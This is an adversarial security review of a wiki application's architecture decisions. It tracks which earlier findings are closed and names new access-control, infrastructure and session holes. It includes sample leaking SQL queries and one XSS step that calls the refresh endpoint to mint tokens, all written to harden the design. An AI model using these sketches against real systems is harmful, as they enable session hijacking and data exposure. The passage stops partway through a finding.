# Spine Review — Adversarial, Pass 3

**Target:** `ARCHITECTURE-SPINE.md` (WikiDocs, revised 2026-08-18, AD-1…AD-24)
**Prior passes:** `reviews/review-adversarial.md`, `reviews/review-adversarial-2.md`
**Lens:** verify round 2's thirteen new holes actually closed; then break what round 2's fixes introduced.
**Context read:** `prd-WikiDocs-2026-08-15/prd.md`, `prd-WikiDocs-2026-08-15/addendum.md`

---

## Verdict

Round 2's diagnosis was correct and the response to it was real: the security boundary moved to the Section and six ADs moved with it. AD-10 checks the Section. AD-17 tags on `max()`. AD-14 floors the level, densifies the ordering, and counts visible-only. AD-15 mandates carry-forward. The ER anchors Flag to Section. Six of round 2's thirteen are genuinely closed.

But the fixes were written **against the examples round 2 gave, not against the classes round 2 named**, and three of them are now load-bearing on each other in ways nobody checked:

1. **AD-14's dense renumbering and AD-15's carry-forward are mutually incoherent.** Dense renumbering destroys the only information the server needs to place carried-forward hidden sections after a reorder. Round 2 flagged the reorder case explicitly as "its own unsolved problem"; the fix that landed made it unsolvable rather than merely unsolved.
2. **AD-15 names the wrong source revision.** "Carried forward unchanged from the **base** revision" reinstates round 2's N4 branch (a) — the silent revert of a cleared editor's `secret` edit — which is the exact failure the clause was written to eliminate. It must read *head*, not *base*.
3. **AD-23 is unbuildable in both of its branches**, and it contradicts AD-20. A Lambda outside the VPC has no security group and reaches RDS only over the public internet; a VPC interface endpoint cannot reach a third-party HTTPS host on the internet, which is what JWKS is. Separately, AD-20 runs Drizzle migrations from a GitHub Actions runner against an RDS instance AD-23 says is private. One of those two ADs is wrong and the spine does not know which.

Two further structural regressions: **AD-22's title and prevention clause are false as written** (the refresh cookie *is* a durable browser credential, and an on-origin XSS does not need to steal a token when it can mint one), and **`audit_event` is an entity with no owning module and many writers, which is a direct AD-7 violation the round-2 convention introduced.**

Round 1's oldest unfixed defect also survives untouched into round 3: **the layer table still forbids a repository from touching another module's tables, while AD-7's new composition contract now *mandates* exactly that.** Three rounds, same contradiction, and the round-2 fix sharpened it.

Still ship-blocking as a build substrate — but the remaining list is short, mostly textual, and concentrated in four places.

---

## Part 1 — Status of round 2's thirteen

| # | Round-2 finding | Status |
|---|---|---|
| N1 | Ordering / anchors / TOC threshold oracles | **PARTIALLY CLOSED** |
| N2 | No composition contract; no section predicate | **PARTIALLY CLOSED** |
| N3 | No level floor; AD-17 filtered on section level alone | **PARTIALLY CLOSED** |
| N4 | Below-level write destroys or silently reverts | **PARTIALLY CLOSED — and regressed** |
| N5 | Token storage, sanitization, CSP all unnamed | **PARTIALLY CLOSED** |
| N6 | AD-10 checked the Article | **CLOSED**, with one new hole from AD-21 |
| N7 | Flags / Suggested Changes at the wrong grain; grant mirror | **PARTIALLY CLOSED** |
| N8 | Snapshot contents, diff level, section identity | **STILL OPEN** |
| N9 | Revision list reports `secret`-section activity | **STILL OPEN** (acknowledged as OQ-5) |
| N10 | Conflict precondition unreachable by AD-15's filtering | **STILL OPEN** |
| N11 | Two diagrams disagree about CloudFront fronting the API | **STILL OPEN — now with a third position** |
| N12 | Cross-grain aggregates; FR-30; timing | **STILL OPEN** |
| N13 | Audit owner, transactions, idempotency, classification rules | **PARTIALLY CLOSED — and regressed** |

Plus round-1 residues carried through round 2: **C1's layer-table contradiction — STILL OPEN**; **C2's title-collision 500 — STILL OPEN**; **C4's `localStorage` content persistence under "cached per actor" — STILL OPEN**; **C7's fail-closed claim handling — STILL OPEN**.

### N1 — **PARTIALLY CLOSED**

AD-14's **Dense ordering** clause closes N1a (the `1, 2, 5` gap) and the **Visible-count thresholds** clause closes N1c (the FR-33 ≥3-heading oracle). Both are exactly right, and the second is a general rule rather than a patch on the one example — good.

**N1b, anchors, is untouched, and the fix made it worse.** FR-33 requires TOC entries to link to their Section, so an anchor crosses the boundary. AD-14 never says what an anchor is. The obvious implementation after "position is renumbered densely" is a position-derived anchor — and position is now **per-viewer**:

> A cleared lead reads an article with sections `A(everyone) S1(secret) B(everyone)`, and copies the link to B from the Contents rail: `…/articles/{id}#s-3`. She pastes it into the team chat. An `everyone`-only member follows it. Their dense projection is `A=1, B=2`, so `#s-3` resolves to nothing — the page loads and jumps nowhere.

That failure is itself the oracle the renumbering was written to remove: a link that works for one member and dangles for another says a section was withheld above it, and the arithmetic says how many. It is worse than the `1, 2, 5` gap because the deep link is a *shared artifact* — it survives the API boundary, is passed between members, and is the primary navigation mode UJ-1 and FR-33 describe.

FR-9 is explicit that both halves must hold: *"Section numbering and anchor links do not skip in a way that reveals a removed Section."* The fix addressed numbering only.

**AD text that would close it:** *"A Section's anchor is a stable content-derived slug of its heading, disambiguated by a suffix on collision, assigned once and stored on the row. It is never derived from position, and it is identical for every viewer. `position` is a rendering ordinal only and never appears in a URL, anchor, or any client-persisted state."*

**Residual N1d.** AD-12 still enumerates the payload as "article + visible sections + tags + permission + TOC together," listing TOC as a peer of sections when AD-14 says it is derived from them. The second-query implementation (`getTocForArticle(actor, articleId)` — actor-first, AD-3-compliant, returns all headings) is still legal. One clause fixes it: *"the TOC is a projection of the returned section array computed in code, never a separately queried field."*

**Residual, low.** UUID v7 section IDs are time-ordered by convention and are the natural anchor fallback; consecutive returned IDs disclose creation-time gaps. Weak, but free to close by not exposing section IDs where a slug will do.

### N2 — **PARTIALLY CLOSED**

The section predicate now exists. `visibleSections(actor)` is the single most important addition in this revision. But the composition contract patched round 2's *example* and left round 2's *class* intact.

AD-7 forbids one thing: the predicate in a `LEFT JOIN … ON`. Round 2 asked for four: never in an outer join's `ON`, **never under `OR`, never under `NOT`, never in a projection.** Three of the four leaks round 2 listed are still fully compliant with the text as written:

- **Disjunctive.** `SELECT f.* FROM flags f INNER JOIN sections s ON s.id = f.section_id WHERE (<visibleSections(actor)>) OR f.raised_by = :actorId` — inner join, condition in `WHERE`, contract satisfied. "Show me my own flags" is a certain product request, and this re-exposes every section the actor flagged before an FR-8 reclassification raised it.
- **Negated.** FR-17's landing invariant ("a Tag without a designated overview Article cannot appear") is naturally written `WHERE NOT EXISTS (SELECT 1 FROM articles a WHERE … AND <visibleArticles(actor)>)`. Inner join, `WHERE`, contract satisfied, meaning inverted: the tag list now reports which tags have overview articles the actor *cannot* see.
- **Projection.** `SELECT a.*, (<visibleArticles(actor)>) AS can_see FROM articles a` for UI badging. Returns every row in the table, tagged.

The rule as written also **states the wrong property.** For an `INNER JOIN`, `ON` and `WHERE` are semantically identical — the distinction AD-7 draws is meaningless in the case it permits and load-bearing only in the case it forbids. The property that actually matters is *inner, conjunctive, un-negated, row-restricting*. A builder who internalizes "put it in WHERE" has learned the symptom.

**AD text that would close it:** *"A predicate is a row-restricting boolean that appears **conjunctively** in a query's `WHERE`, or in the `ON` of an `INNER JOIN` whose joined relation is required. It never appears in a `LEFT`/`RIGHT`/`FULL JOIN … ON`, never as an operand of `OR`, never under `NOT` or inside `NOT EXISTS`, and never in a projection. Enforced by a contract test that enumerates every query in the repository layer and asserts the shape."*

**Which predicate is required at which grain is still unstated** — see New Hole H2.

**And the layer-table contradiction round 1 raised is now three rounds old and sharper than ever.** Line 31: *"`repository` … May depend on: Drizzle, own module's tables, the shared security predicate."* AD-7's new contract requires the flags repository to write `INNER JOIN sections s ON …` — the **articles module's table**, which the layer table forbids. There is still no legal implementation of the thing AD-7 mandates. The layer table also still says "the shared security predicate," singular, and the source tree still says `articles/ # … exports the security predicate (AD-7)`, singular. Three places in one document disagree with AD-7 about how many predicates exist and who may use them.

Round 2's recommendation to move both predicates to `common/authz/` — which would resolve the layer-table conflict *and* the `articles ↔ flags` cycle magnet in one move — was not adopted, and no reason is recorded.

### N3 — **PARTIALLY CLOSED**

The floor is stated and AD-17 uses `max(section.level, article.level)`. The direct leak round 2 found (a `None@secret` member matching an `everyone`-marked section inside a `secret` article) is closed on the search surface. Three things did not land:

- **The floor has no enforcement mechanism.** Round 2 asked for a database check constraint. AD-14 states the floor as prose. A cross-row check constraint is not expressible in Postgres without a trigger or a denormalized `article_level_ord` column on `sections`, so "state the invariant and hope" is what a builder will do.
- **Nothing says what FR-8 reclassification does to the floor.** Raising an Article from `everyone` to `secret` puts every `everyone` Section it contains in violation. Is the reclassification rejected? Does it cascade, raising each section to the new article level? Does it leave violations in place? This is a supported MVP operation (FR-8) that breaks a stated invariant, and no AD notices. See New Hole C4.
- **"May a member set a Section above their own ceiling?"** — round 2 asked, still unanswered, and AD-15 made the consequence permanent. See New Hole H4.

### N4 — **PARTIALLY CLOSED, and regressed**

AD-15's carry-forward clause picks round 2's branch (c) — the correct branch — and says so in the right words: *"A write may only create, modify, or delete Sections the actor could see. Sections withheld from the actor are carried forward unchanged … never reconstructed from the client payload."* The destruction path (branch b) is closed. The Deferred entry was correctly rewritten to say writes are carry-forward rather than undecided.

Then two things broke it. Both are New Holes below and both are textual:

- **C1** — the ordering half, which round 2 named as unsolved, is now *unsolvable* because AD-14's dense renumbering removed the mapping.
- **C2** — "from the **base** revision" reinstates branch (a), the silent revert.

Deletion semantics are also unspecified: if a below-level actor deletes visible Section B, and a hidden `secret` section sat nested under B's heading (FR-33 nests by heading depth), the hidden section is orphaned under an unrelated parent — or, if a builder implements a subtree delete, the destruction path reopens through the back door.

### N5 — **PARTIALLY CLOSED**

AD-21 and AD-22 are the right two ADs and the class is much smaller than it was. `localStorage` for the access token is dead, the CSP exists in principle, and sanitization exists in principle. Every residue round 2 named about *specificity* survived, plus new ones — see New Holes C5, C6, H5, H6, H7.

Round 2's C4 residue is also **completely untouched**: AD-5 still permits grant-shaped content "cached per actor," which still licenses `persistQueryClient` writing `secret` article bodies to `localStorage` keyed by a non-secret `sub`, surviving logout on the shared shop laptop the PRD describes. AD-22 protects the *token* and says nothing about the *content*. The one-line fix round 2 asked for — *"per actor **and** held in memory only, cleared on sign-out, never persisted to disk or `localStorage`"* — was applied to the credential and not to the data.

### N6 — **CLOSED**

AD-10 now checks the containing Section and gives a number (5 minutes). This is a clean close of the finding as stated.

Two of round 2's three attached gaps remain, and AD-21 turned one of them from a possibility into the default — see New Hole C3. Infrastructure access logs (CloudFront/S3 recording presigned URIs) remain outside AD-13's scope, unmentioned.

### N7 — **PARTIALLY CLOSED**

`SECTION ||--o{ FLAG : "anchors"` closes the Flag half of N7a, and the prose under the ER diagram states the consequence. Two gaps:

- **`SUGGESTED_CHANGE` still hangs off `ARTICLE`.** Round 2 said explicitly "the same applies to SUGGESTED_CHANGE." A Suggested Change is a proposed *edit*, so after AD-15 it is necessarily section-scoped, and its approval is a write governed by carry-forward. Leaving it article-grained means the approval path has no defined section set — see New Hole H3.
- **The Flag fix is asserted in ER prose, not in an AD.** No decision says a Flag's *queue*, *count*, or *notification* is filtered by its section's effective level, and no predicate composition is named for it. The flags repository would need `visibleSections`, which the layer table forbids it from reaching (N2 above).

**N7b, the grant mirror, is STILL OPEN** — promoted from invisible to acknowledged (Open Question 6 states it honestly and names the strain correctly) but not decided. FR-22 (reviewer picker) and FR-35 (flag notification fan-out) are both §8.1 MVP and both force the decision on day one. An open question is not a decision a builder can build from.

**N7c** — write-time notification prose surviving reclassification — unaddressed.

### N8 — **STILL OPEN**

AD-15 gained a carry-forward clause and gained nothing about what a snapshot *contains*. All three sub-findings stand verbatim:

- Does `SECTION_SNAPSHOT` copy the level or reference the live row? The `coalesce(s.level_ord, 0)` fail-open path for sections deleted in a later revision is untouched, and AD-14's fail-closed posture is still stated only for live reads.
- Which level filters a diff across a reclassification? PRD FR-8's `[ASSUMPTION]` ("Revisions retain the level they were written under") still resolves, applied to sections, to the *leaking* branch, and nothing in the spine notices.
- **Section identity across revisions is still never stated — and AD-15's new carry-forward clause silently hard-depends on it.** "Carried forward unchanged" is meaningless without stable identity across the base and the head. The round-2 fix consumed a guarantee the spine does not provide.

### N9 — **STILL OPEN**

Open Question 5 states the finding accurately and ends "Undecided." The last-edited timestamp — which UJ-4's entire climax turns on — is not mentioned even as a question, and neither is what a per-actor ETag *should* be derived from now that AD-5 forbids the obvious source.

### N10 — **STILL OPEN**

AD-6 is unchanged. Its precondition is still "if the article has advanced," not "if a section the actor can see has advanced." Both of round 2's outcomes survive, and the second is now guaranteed rather than merely possible, because AD-15 mandates that both panes of the reconcile view be filtered projections: the below-level member is shown two byte-identical documents, told who saved and when (which is N9 promoted into a modal), and blocked from saving with nothing to reconcile. FR-14's "the Member copies across what they need" is unperformable.

The liveness consequence stands: a below-level editor is blockable indefinitely by churn they cannot see, cannot resolve, and cannot be told about.

### N11 — **STILL OPEN, and there is now a third position**

Unchanged:
- Invariants diagram, line 39: `B -->|"JWT bearer"| G["API Gateway"]` — browser calls API Gateway directly.
- Deployment diagram, line 256: `P0["CloudFront"] --> P2["API Gateway"]` — CloudFront fronts the API.

**AD-24 was added on top of the unresolved contradiction and takes a side without correcting either diagram.** *"The SPA fallback is implemented by a CloudFront Function scoped to non-API paths"* presupposes that API paths exist on the distribution. If the invariants diagram is right, there are no API paths on the distribution, AD-24's scoping clause is a no-op, and the finding it was written to prevent cannot occur in the first place. So the spine now has three positions in three places on one question.

This is no longer a documentation defect. Two of the three new ADs are load-bearing on the answer:

- **AD-22's refresh cookie.** If the browser calls API Gateway directly, the SPA (CloudFront domain) and the API (execute-api domain) are different registrable origins, so the refresh cookie is a **third-party cookie** — blocked by default in current Safari and Firefox, and by Chrome's tracking protection. `SameSite=Strict` makes it worse; `SameSite=None` requires the cookie be sent cross-site and reintroduces CSRF. **AD-22 does not work at all in the invariants diagram's deployment.**
- **AD-24 is meaningless** in that deployment, as above.

Everything else round 2 said about this still applies and is still absent: no cache policy named for the API behaviour, no statement that `Authorization` is in the cache key or forwarded, no CORS policy or allowed-origin list, and AD-5 still says *"the static bundle and Grant-independent assets cache freely"* with no `index.html` exception — so a returning member runs a stale client, including a client with an unpatched XSS sink, for the life of the TTL.

**AD text that would close it:** *"CloudFront is the single public origin. The distribution carries two behaviours: `/v1/*` → API Gateway with a cache policy that disables caching and forwards `Authorization` and `Cookie`; `/*` → S3 with OAC. Hashed assets are `immutable, max-age=31536000`; `index.html` is `no-cache`. The API is not reachable at its execute-api hostname. All requests are same-origin, so no CORS policy is served and none may be added."* The invariants diagram must then be corrected to match.

### N12 — **STILL OPEN**

AD-17 gained titles-and-tags-at-article-level, which closes round 2's C3 follow-on. The aggregates are untouched:

- No rule that search totals are `COUNT(DISTINCT article_id)` computed **before** `LIMIT`. AD-16 says filtering precedes counting; it says nothing about the two-grain de-duplication AD-17 created, and a `DISTINCT ON` applied after `LIMIT 20` returns fewer than twenty articles — round 1's short-page leak, reintroduced inside a single query AD-16 approves.
- No rule that `ts_rank` aggregation across an article's sections runs over visible sections only. An article's *position* in the result list is still a function of withheld content.
- **FR-30 Random Article still has no AD at all.** The Capability Map still routes FR-27–FR-30 to AD-3, AD-12, and AD-16, none of which supplies a sampling mechanism. FR-30's explicit promise — *"no timing or response difference reveals that eligible-but-inaccessible Articles were skipped"* — is unaddressed and unmentioned across three review rounds.
- **AD-4 still omits timing** from its prevention clause while PRD §5 and FR-30 still promise indistinguishable timing *and payload size*. Nothing scopes the NFR down. AD-14 makes payload-size indistinguishability structurally impossible at the section grain, correctly and necessarily — but the PRD still promises it and the spine still does not say so.
- **New consequence of AD-17's split index.** FR-31 requires exact title matches to rank first. Combining an article-grain title/tag vector with a section-grain body vector into one ranked list requires a `UNION` across two relations carrying two different level filters, de-duplicated by article after both filters and before `LIMIT`. Nothing states this, and the naive implementation (union then limit then distinct) is the short-page leak again.

### N13 — **PARTIALLY CLOSED, and regressed**

Closed: nothing.
Regressed: the audit fix introduced an AD-7 violation — see New Hole H1.

Still open, unchanged: section-classification rules; the FR-24 reminder gate as a stated accepted consequence; transaction boundaries across module services (`FlagsService.raise()` → `NotificationsService.create()`, same transaction or a silently lost notification); an idempotency key on save (still absent, and AD-6's precondition still turns a double-submit into UJ-5's reconcile modal against yourself); the AD-number collision note; the unauthenticated SPA shell vs FR-1.

Also still open from round 2's C2: **the title-collision endpoint is still not named as a documented exception to AD-4.** Two concurrent creates race past FR-13's pre-check, one hits the unique index, and AD-4's default branch correctly turns it into an opaque fixed-shape 500 for a legitimate author. And the Deferred rate-limiting trigger ("if the title oracle is ever exploited in volume") still has no detection surface — AD-13 logs denials, and a create-collision is a write precondition failure, not a denial.

Also still open from round 2's C7: **fail-closed claim handling.** AD-18 gained `iss`/`aud`/expiry validation and the startup assertion — both requested, both landed, both good. But no AD says a **missing, malformed, or unrecognised grant claim resolves to `None`**, and none says WikiDocs re-clamps FR-6's non-increasing rule locally. AD-18 governs the token's *envelope*; nothing governs its *payload*. Defaulting a missing grant to `view` is what makes local development pleasant, and it is exactly the mistake this spine has now failed to forbid three times. Nothing governs the client's build-time config either (a dev-pointed Vite bundle published to the production S3 origin is covered by nothing).

---

## Part 2 — New holes introduced by round 2's fixes

### C1 — AD-14's dense renumbering makes AD-15's carry-forward unimplementable under reorder — **CRITICAL**

**Satisfies:** AD-14 (dense ordering), AD-15 (carry-forward), AD-6, AD-16. Every rule in the spine is obeyed.

True stored article:

| position | section | level |
|---|---|---|
| 1 | A | everyone |
| 2 | S1 | secret |
| 3 | B | everyone |
| 4 | S2 | secret |
| 5 | C | everyone |

An actor with `{everyone: Edit, secret: None}` opens the editor. AD-14 renumbers densely before the payload leaves: they receive `A=1, B=2, C=3`. They drag C to the top and save. The client sends `C=1, A=2, B=3`.

The server must now honour AD-15: carry S1 and S2 forward unchanged. **Unchanged where?** Their stored positions were 2 and 4, which in the incoming payload's coordinate space now denote A and… nothing. The actor's position space is a per-viewer fiction, and **AD-14 deliberately destroyed the information required to invert it**. Every implementation is a guess:

- **Append hidden sections at the end.** S1 and S2 move to the bottom of the document. A `secret`-cleared reader sees the article's meaning silently rearranged, and the actor who caused it cannot be told.
- **Pin hidden sections to their absolute stored positions.** S1 now sits between C and A instead of between A and B. S1 was written as a follow-on to A; it now reads as a follow-on to C.
- **Anchor each hidden section to its preceding visible sibling and recompute.** This is the only defensible rule, and it requires a `preceding_visible_section_id` maintained per hidden section on every write by every actor at every level. **Nothing in the spine mentions it.**

Note the direction of the damage: *before* dense renumbering, a client round-tripping `1, 2, 5` gave the server unambiguous absolute coordinates to interleave against. The round-2 fix for the ordering **oracle** removed the substrate for the round-2 fix for the ordering **write**. The two clauses are in the same AD-pair and neither mentions the other.

**AD text that would close it:** *"Ordering is expressed relationally, not positionally. Each Section stores `after_section_id` — the identity of the Section it follows, or null for the first. A write from an actor who cannot see every Section re-links only the visible chain; each withheld Section retains its `after_section_id`, and where that target was removed by the actor it re-links to the nearest surviving predecessor. Positional integers are computed at read time for rendering only, never accepted on write. A reorder that cannot be applied without moving a withheld Section is rejected as a conflict (AD-6), not silently resolved."*

### C2 — AD-15 carries forward from the **base** revision, which reinstates the silent revert — **CRITICAL**

**Satisfies:** AD-15 as literally written.

AD-15: *"Sections withheld from the actor are **carried forward unchanged from the base revision** by the server."*

Base is defined by AD-6 as *"the base revision it was opened against."* So:

> r12 (base) — `A(everyone) S1(secret, text = "supplier: Vendor A")`
> r13 — the Brakes lead, cleared for `secret`, corrects S1 to "supplier: Vendor B, Vendor A discontinued."
> An `Edit@everyone` member holding r12 as their base saves an edit to A.
> The server carries S1 forward **from r12** and writes r14 containing `A' + "supplier: Vendor A"`.

The correction is gone from the live article. No cleared reader is told. The acting member cannot be told, because telling them would name the section. This is round 2's N4 **branch (a)** — the silent revert — which AD-15's clause exists to prevent, restored by naming the wrong revision.

AD-6's precondition partially masks this on the normal write path (r13 advanced the head, so the r12-based write is rejected). It does **not** mask it on the two paths that matter:

- **Rollback**, where an old revision is the base by definition. AD-15's rollback sentence — *"restoring a Revision restores only the sections the actor may see, carrying the rest forward"* — inherits "from the base revision" by proximity, and the base *is* the revision being restored. A below-level rollback to r7 therefore reverts every `secret` section to its r7 state. This is precisely the FR-20 case round 2 said forces the decision on day one.
- **Suggested-change approval** (FR-23), where the proposal was authored against a base that is by construction stale.

Withheld sections must be carried forward from the **head**, never from the base — the base supplies only the *visible* set the actor edited against.

**AD text that would close it:** *"Withheld Sections are carried forward from the **current head revision**, never from the base. The base revision supplies only the visible Sections the actor's write is reconciled against. On rollback, visible Sections are restored from the target Revision and withheld Sections are copied from the head unchanged; a rollback therefore never alters content the actor could not see."*

### C3 — AD-21's markdown makes AD-10's presigned URL a stored, permanent capability — **CRITICAL**

**Satisfies:** AD-10 (section check, 5-minute TTL), AD-21 (markdown storage), AD-12 (one request per surface).

Round 2 asked that AD-10 state the presigned URL is minted per request and never stored. It does not. AD-21 then made storing it the *default*, because **markdown's only way to reference an image is a literal URL in the body**: `![Rear wing detail](https://bucket.s3…?X-Amz-Signature=…)`.

A builder chasing AD-12's one-request goal for a body full of images writes the presigned URL into the section markdown at upload time. Result:

- The URL is now content. It is snapshotted into every Revision (AD-15), indexed by full-text search (AD-17), returned in diffs, and quoted in suggested-change previews.
- It survives FR-8 reclassification: the section is raised to `secret`, and the URL sitting in r14's snapshot still resolves for anyone holding it.
- AD-10's 5-minute TTL guarantees only that it breaks within five minutes — so the feature is *also broken*, which is how a builder discovers the problem and "fixes" it by extending the TTL to a week.

The two ADs are three pages apart and neither mentions the other. The Capability Map still governs FR-16 with **AD-10 alone**, mentioning neither AD-14 nor AD-21.

**AD text that would close it:** *"Media is referenced in stored markdown by opaque identity only — `![alt](media:{uuid})`. A presigned URL is never written into content, a Revision, an index, or a log. The read path resolves each `media:` reference at response time, checking the containing Section (AD-10) and minting a URL for that response only. A client whose URL expires re-requests the reference; it does not cache the URL."*

Attached and still open: **a media object's `section_id` is fixed at upload, but markdown is copy-pasteable.** An editor moving an image from a `secret` section into an `everyone` one produces either a permanently 404-ing image (if the check follows the original section) or a leak (if the reference re-parents on paste). Unspecified.

### C4 — FR-8 reclassification breaks AD-14's floor and staleness-poisons AD-17's index — **CRITICAL**

**Satisfies:** AD-14 (floor as prose), AD-17 (`max()` tag), FR-8 (a supported MVP operation).

Both round-2 fixes are **denormalizations of a value that a supported operation changes**, and neither AD says who recomputes them.

**The floor.** Raising an Article from `everyone` to `secret` (FR-8) leaves every `everyone`-marked Section in it violating `section.level >= article.level`. AD-14 states the floor as an invariant, not as a constraint, and states nothing about maintenance. Three builders produce three behaviours: reject the reclassification, cascade it to sections, or leave the violations.

**The index.** AD-17 tags each section's vector with `max(section.level, article.level)` — a value computed at index time from two rows. When the article's level changes, every one of its section vectors is stale. Nothing recomputes them. A `secret`-raised article's sections remain matchable at `everyone`, and the search surface — the one round-2 fix that was supposed to make this class impossible — becomes the leak. This is round 2's N3 with a timing dimension the fix introduced.

**And it compounds.** The spine never says what `visibleSections(actor)` *computes*. Given AD-14 asserts the floor, the obvious and efficient implementation is `section.level_ord <= :ceiling` — the article's level need not be consulted, because the floor guarantees it is lower. So **any floor violation, from any source — reclassification, a migration, a bug — becomes an immediate content leak on every section-grain read**, because the one predicate that could have caught it was written to trust the invariant.

**AD text that would close it:** *"A Section stores `article_level_ord`, maintained by a trigger, and carries a check constraint `level_ord >= article_level_ord`. `visibleSections(actor)` filters on `greatest(section.level_ord, article.level_ord) <= ceiling` and never trusts the floor — the floor is a data-integrity invariant, the `greatest()` is the security control, and both are required. Reclassifying an Article to a higher level raises every Section below the new level in the same transaction, rewrites their search vectors' level tags, and writes one `audit_event`. Reclassification downward does not lower any Section."*

### C5 — AD-23 is unbuildable in both branches, and it contradicts AD-20 — **CRITICAL**

**Branch 1: "the function stays outside the VPC and reaches RDS through its endpoint with security groups restricted to the function's security group."**

A Lambda outside a VPC **has no security group and no ENI.** It egresses from AWS-managed, unannounced address space. The clause as written cannot be satisfied. The only way to make a non-VPC Lambda reach RDS at all is `publiclyAccessible: true` with an inbound rule that cannot name a source narrower than a large AWS range or `0.0.0.0/0`. **So the branch the spine offers first is either impossible or puts the entire content database on the public internet, protected by a password.** Yes — as asked — this branch exposes RDS publicly.

**Branch 2: "it sits in the VPC with a VPC endpoint for the outbound call."**

The outbound call is the AD-8 JWKS fetch against the team's auth service. **A VPC interface endpoint reaches AWS services and PrivateLink partners — not an arbitrary HTTPS host on the internet.** Unless the auth service is in the same account/VPC and fronted by a PrivateLink service (unstated, and a hard dependency on a service Open Question 1 says does not exist), this branch cannot fetch JWKS either.

**And AD-20 contradicts both.** *"GitHub Actions is the only path to production: it runs … Drizzle migrations, and the deploy."* A GitHub-hosted runner reaching a private RDS instance requires either public accessibility (contradicting AD-23's intent) or an in-VPC migration executor — a CodeBuild project, a bastion, or a migration Lambda — which the spine never mentions. The two newest ADs cannot both be satisfied and the spine does not know it.

**Cost, which is AD-23's entire motivation:** an in-VPC Lambda also loses reachability to **Secrets Manager** (Conventions: "secrets in AWS Secrets Manager") and to S3 for media writes. Secrets Manager needs an *interface* endpoint at roughly $7.20/month per AZ plus data charges; S3 needs a *gateway* endpoint, which is free. So the NAT-avoidance saves $32.85 and spends $7–15 of it back, against a stated envelope of "$17–19 verified" — and the endpoint cost appears in neither AD-23 nor the Cost envelope row.

**AD text that would close it:** *"The Lambda sits in private subnets with no NAT Gateway. A **gateway** endpoint serves S3; an **interface** endpoint serves Secrets Manager, at a stated cost added to the envelope. The JWKS fetch does not cross the VPC boundary at all: the issuer's public keys are supplied as deploy-time configuration from Secrets Manager, refreshed by a deliberate redeploy on key rotation — which AD-18's single-pinned-issuer rule already makes a rare, deliberate event. Migrations run from an in-VPC CodeBuild project that GitHub Actions invokes; the runner never holds a database credential and RDS is never `publiclyAccessible`."*

### C6 — AD-22's title and prevention clause are false; XSS on-origin is still total compromise — **CRITICAL**

AD-22 claims: *"**The browser never holds a durable credential**"* and *"a script injected into article content has no credential to steal and no origin to run from."*

Both are wrong, and a builder will trust them and stop.

- **The refresh token is durable, is in the browser, and is strictly more powerful than the access token** — it mints new ones. It is not JS-*readable*, which defeats exfiltration. It does not need to be read to be used: an XSS payload on the WikiDocs origin calls `fetch('/v1/auth/refresh', {credentials:'include'})`, the httpOnly cookie rides along automatically, and the payload holds a valid access token. It repeats this for the cookie's entire lifetime, which the spine **never bounds** — AD-9 bounds the access token at one hour and says nothing about the refresh token's life.
- **"No origin to run from"** is not a property the design has. The payload runs *on the WikiDocs origin*, which is precisely why the cookie is sent. That is the definition of the attack.

The net effect is unchanged from round 2's N5: a stored payload in an `everyone` article executes in a `secret`-cleared lead's browser and walks the entire `secret` corpus through the API as the lead, passing AD-2's three enforcement points, AD-14's row filtering and AD-16's SQL filtering, because every request is genuinely the lead's. AD-22 reduces the *blast radius over time* (no token survives the tab) and does not reduce the *blast radius in the moment* at all.

This matters because the AD's overstated claim is load-bearing on how seriously a builder takes AD-21. A builder who believes "there is no credential to steal" will ship a permissive sanitizer.

**AD text that would close it:** *"The refresh cookie is a durable credential and is treated as one: it is one-time-use and rotated on every refresh, with reuse of a consumed token revoking the whole family; its absolute lifetime is 7 days. The refresh endpoint is `POST` only, requires a double-submit CSRF token, and is same-origin (AD-24/N11). **Note the residual explicitly:** script execution on the WikiDocs origin is full compromise of the acting member's access, because the cookie is sent automatically. AD-21's sanitization and this AD's CSP are the controls that prevent it; token storage only bounds how long a compromise outlives the tab."*

---

### H1 — `audit_event` is an entity with many writers and no owning module — **HIGH**

**Satisfies:** the new Audit records convention, exactly as written.

The convention: *"written to a dedicated `audit_event` table **by the acting module's service**."* AD-7: *"each entity has exactly one owning module, and cross-module **writes** go through the owning module's service."* The convention mandates the thing the AD forbids, and the source tree lists seven modules, none of them `audit/` — round 2's exact finding, now with a table attached and still no owner.

Consequences a builder hits immediately: the schema lives in whichever module's directory got there first; the write shape drifts per module; and **no rule governs reading audit rows.** Audit rows reference `secret` articles by ID with actor and action. Whoever builds the reader (PRD Open Question 6) needs `visibleArticles` — which per the layer table they may not reach — and needs a rule for whether an audit row about a section is filtered at the section's level. None exists.

**Text that would close it:** an `audit/` module in the source tree owning the entity, with a single `AuditService.record()` other services call inside their own transaction, and one sentence: *"audit reads are filtered by the same predicates as any other read; an event referencing a resource the actor cannot see is not returned and is not counted."*

### H2 — the two predicates have no grain rule, so `visibleArticles` alone is a legal way to return every Section — **HIGH**

**Satisfies:** AD-7 (both predicates exist, contract obeyed), AD-16, AD-3, AD-12.

AD-7 says two predicates exist and how to compose them. It never says **which is required when.** AD-12's bundled article read is the highest-traffic query in the product:

```sql
SELECT a.*, s.*
FROM articles a
INNER JOIN sections s ON s.article_id = a.id
WHERE a.id = :id AND <visibleArticles(actor)>;
```

Inner join. Condition in `WHERE`. Conjunctive. Not negated. Not in a projection. **Fully compliant with AD-7's contract, and it returns every `secret` section in the article.** `visibleArticles` is the predicate that existed first, the one the source-tree comment names in the singular, and the one whose name matches the resource being fetched — it is the one a builder reaches for.

**AD text that would close it:** *"Grain rule: any query whose result rows are Sections, or contain Section-derived data (content, headings, TOC entries, snippets, diffs, flags, media references, counts over sections), **must** compose `visibleSections`. `visibleArticles` is never sufficient for a Section-grain result, and composing it alone on such a query is the defect the AD-7 contract test exists to catch."*

Related and unstated: **what does an article render as when the actor can see it but none of its Sections?** The floor permits an `everyone` article whose every section is `secret`. The actor gets a title, a permission statement, no TOC (AD-14's threshold), and zero content. FR-9 requires rendering *"without a conspicuous placeholder indicating removed content"* — an empty article body is the most conspicuous placeholder available. No AD covers this and it is a direct product of the floor + row-filtering design.

### H3 — whose visibility governs carry-forward on a Suggested Change approval — **HIGH**

**Satisfies:** AD-15, FR-21, FR-22, FR-23; `SUGGESTED_CHANGE` still article-grained in the ER.

A `Comment@everyone` member authors a Suggested Change against their redacted projection. A reviewer approves it, and FR-23 says approval "produces a new Revision **crediting the original submitter**." AD-15 says a write carries forward sections withheld **from the actor**. Two actors are involved and the AD names one.

